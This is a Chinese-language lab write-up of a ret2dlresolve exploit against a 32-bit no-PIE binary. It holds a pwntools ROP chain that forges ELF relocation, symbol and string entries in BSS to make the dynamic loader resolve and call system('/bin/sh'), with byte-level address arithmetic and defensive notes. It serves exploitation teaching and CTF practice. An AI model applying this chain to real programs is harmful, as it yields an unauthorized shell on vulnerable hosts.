# 07 ret2dlresolve（自选高级 ROP：劫持动态链接解析，无信息泄露）

> 本题对应 CTF-Wiki 高级 ROP 之 ret2dlresolve，是本实验自选综合题。目标是在**不泄露任何地址**、程序也未直接引用 `system` 的前提下，通过伪造 ELF 动态链接数据结构，诱使加载器的运行时解析器替我们"解析"出 `system` 并调用。本章给出完整原理、逐字节手工推导与实测闭环。

## 1. 问题背景：从 ret2libc3 的局限出发

06 题 ret2libc3 必须先泄露 GOT、反推 libc 基址，再回卷重入，依赖两个条件：存在可泄露的已解析函数、程序可稳定重入。ret2dlresolve 走另一条路——直接复用动态加载器（ld-linux）自带的符号解析流程，让它在正常的延迟绑定（lazy binding）路径里读取我们伪造的数据，从而把一个本不存在的"重定位项"解析为 `system`。整个过程不需要知道 libc 基址，也不需要二次触发。

## 2. ELF 延迟绑定机制回顾

动态二进制启动时并不立即解析所有外部函数，而是在首次调用时由动态链接器解析。涉及以下结构（地址取自本题二进制，见 `evidence/dl_tables.log`）：

| 结构 / 节 | 本题地址 | 作用 |
|---|---|---|
| `.plt`（PLT[0]） | `0x08049030` | PLT 第 0 项，压 link_map 指针后跳解析器 |
| `.got.plt` | `0x804c000` | GOT.PLT 表，含 link_map 与 resolver 地址 |
| `.rel.plt`（DT_JMPREL） | `0x0804832c` | Elf32_Rel 重定位项数组，每项 8 字节 |
| `.dynsym`（DT_SYMTAB） | `0x0804820c` | Elf32_Sym 符号表，每项 16 字节 |
| `.dynstr`（DT_STRTAB） | `0x0804828c` | 符号名字符串表，以 `\0` 分隔 |

调用 `func@plt` 时，PLT 桩把该函数对应的**重定位参数 reloc_arg** 压栈，再进 PLT[0]，最终进入 `_dl_runtime_resolve(link_map, reloc_arg)`。在 i386 上，`reloc_arg` 是相对 `.rel.plt` 起始的**字节偏移**（注意：x86_64 传的是表项下标，i386 直接传字节偏移，这是本题手工推导的关键差异点）。解析器据此：

1. 由 `JMPREL + reloc_arg` 找到 `Elf32_Rel`，读出 `r_offset`（要回填的 GOT 槽）与 `r_info`（低 8 位为重定位类型，高位为符号在 `.dynsym` 的下标）；
2. 由 `SYMTAB + (r_info>>8)*16` 找到 `Elf32_Sym`，其 `st_name` 是相对 `.dynstr` 的字符串偏移；
3. 在 `.dynstr` 取出符号名，调用字符串查找得到函数真实地址，写入 `r_offset` 指向的 GOT 槽并跳转执行。

攻击核心：把伪造的 `Elf32_Rel`、`Elf32_Sym` 和字符串 `"system"` 布置到一块可写内存（BSS），并让 `reloc_arg` 越过合法表项范围、正好指向我们的伪造结构。解析器只做"基址 + 偏移"的算术，不校验这些结构是否落在原节区内，于是被诱导解析 `system`。

## 3. 适用条件与保护面

```text
Arch: i386-32-little  RELRO: Partial RELRO  Stack Canary: No canary found
NX: NX enabled        PIE: No PIE (0x8048000)
```

成立条件：存在可写内存（Partial RELRO 下 `.got.plt`/BSS 可写）、能通过 ROP 调用 `gets` 把伪造数据写入、能控制 PLT[0] 的 reloc_arg。若启用 Full RELRO/BIND_NOW，GOT 只读且启动即全量解析，此手法失效——这也是重要的防御对照点。

## 4. 利用构造（pwntools 自动化 + 手工核对）

exp 使用 pwntools 的 `Ret2dlresolvePayload` 生成伪造数据，同时本题额外编写独立解析脚本逐字段核对，确保理解其内存布局而非黑盒调用。

```python
data_addr = elf.bss() + 0x200                 # 伪造区，样例 0x804c224
dl = Ret2dlresolvePayload(elf, "system", ["/bin/sh"], data_addr=data_addr)
rop = ROP(elf)
rop.gets(data_addr)                           # gets 把伪造结构写入 BSS
rop.ret2dlresolve(dl)                         # PLT[0] + 伪造 reloc_arg
# 发送 1：b'A'*108 + rop.chain()
# 发送 2：dl.payload（伪造的字符串/符号/重定位项）
```

选择 `.bss()+0x200` 而非紧贴上界，是为伪造结构预留对齐与增长空间，避免触碰已用 GOT 数据。

## 5. 逐字节手工推导（实测数据，见 evidence/dl_forgery.log）

动态基址：`STRTAB=0x0804828c`、`SYMTAB=0x0804820c`、`JMPREL=0x0804832c`；伪造区 `data_addr=0x804c224`，`reloc_arg=0x3f10`，payload 共 40 字节。内存布局自上而下为：符号名字符串、伪造 Elf32_Sym、伪造 Elf32_Rel、参数字符串。

### 5.1 伪造 Elf32_Rel

i386 下 `reloc_arg` 为字节偏移，故：

```text
rel_addr = JMPREL + reloc_arg
         = 0x0804832c + 0x3f10 = 0x0804c23c   （落在伪造区 +0x18）
解析得到 r_offset = 0x0804c224   （回填 GOT 槽，指向伪造区自身）
         r_info   = 0x00040207
           ├ 低 8 位 type = 0x07 = R_386_JUMP_SLOT
           └ 高位 sym 下标 = 0x00040207 >> 8 = 0x402 = 1026
```

### 5.2 伪造 Elf32_Sym

```text
sym_addr = SYMTAB + 1026*16
         = 0x0804820c + 0x4020 = 0x0804c22c   （伪造区 +0x08）
字段：st_name=0x3f98, st_value=0, st_size=0, st_info=0, st_other=0, st_shndx=0
```

`st_shndx=0`、`st_info=0` 使符号被当作普通全局函数处理，绕过版本/绑定校验。

### 5.3 符号名与参数

```text
name_addr = STRTAB + st_name = 0x0804828c + 0x3f98 = 0x0804c224
该处 8 字节 = "system\0"            （伪造区 +0x00）
参数 "/bin/sh\0" 位于 0x0804c244    （伪造区 +0x20），作为 system 的第 1 参数
```

### 5.4 闭环校验（脚本断言全部成立）

```text
JMPREL + reloc_arg = 0x0804c23c == 伪造 Elf32_Rel 地址           ✔
SYMTAB + 1026*16    = 0x0804c22c == 伪造 Elf32_Sym 地址          ✔
STRTAB + st_name    = 0x0804c224 处内容为 "system"               ✔
```

三条"基址+偏移"链条与 payload 内实际字节完全自洽。解析器沿合法算法读取到的正是攻击者数据，最终把 `system` 真实地址解析出来并以 `"/bin/sh"` 为参数调用。

## 6. 与 ret2libc3 的思路对比

| 维度 | 06 ret2libc3 | 07 ret2dlresolve |
|---|---|---|
| 是否需信息泄露 | 需要泄露 GOT 反推基址 | 不需要任何地址泄露 |
| 是否需重入 | 需要回 `_start` 二次触发 | 一次 ROP 完成 |
| 对 libc 版本依赖 | 需匹配 libc 算偏移 | 不依赖具体偏移，通用性更强 |
| 核心被利用对象 | libc 函数固定偏移 | 动态加载器解析逻辑本身 |
| 失效条件 | 无可泄露点/不可重入 | Full RELRO/BIND_NOW、GOT 只读 |

ret2dlresolve 更"贴近根"：它不与具体 libc 版本搏斗，而是劫持加载器信任的数据结构，因此在 No PIE + Partial RELRO 的 32 位目标上非常通用。

## 7. 结果与验证

cyclic 自检偏移 108；一次 `gets` 写入伪造结构后，PLT[0] 以伪造 reloc_arg 进入解析器，成功解析并执行 `system("/bin/sh")`，`check_shell` 令牌回读确认。10 轮回归 ASLR=2 下 10/10 成功——由于全程不依赖 libc 绝对地址，ASLR 开启不影响其成功率，这正印证了"无泄露利用"的特征。证据见 `evidence/dl_tables.log`（节区基址）、`evidence/dl_forgery.log`（手工推导与闭环）、`evidence/disasm_main.log`。

## 8. 小结与防御

本题展示了攻击面可以从"函数/代码"上升到"加载器元数据"：当信任边界内的数据结构可被攻击者控制时，合法的解析流程本身会成为利用原语。工程实现中的真实认知点是 i386 `reloc_arg` 为字节偏移而非下标，以及 pwntools payload 按"字符串→符号→重定位项"的对齐布局（payload 起始并非 Elf32_Rel，初版解析脚本因此越界，后经阅读 pwntools `ret2dlresolve.py` 源码纠正）。

防御层面：Full RELRO（含 BIND_NOW）使 GOT 只读并在启动时完成全部解析，直接消除该伪造空间；PIE+ASLR 抬高地址预测难度；栈金丝雀阻止返回地址覆盖；符号解析硬化与对越界重定位项的校验亦能缓解。纵深防御仍以"先不让攻击者获得可写控制结构的能力"为根本。
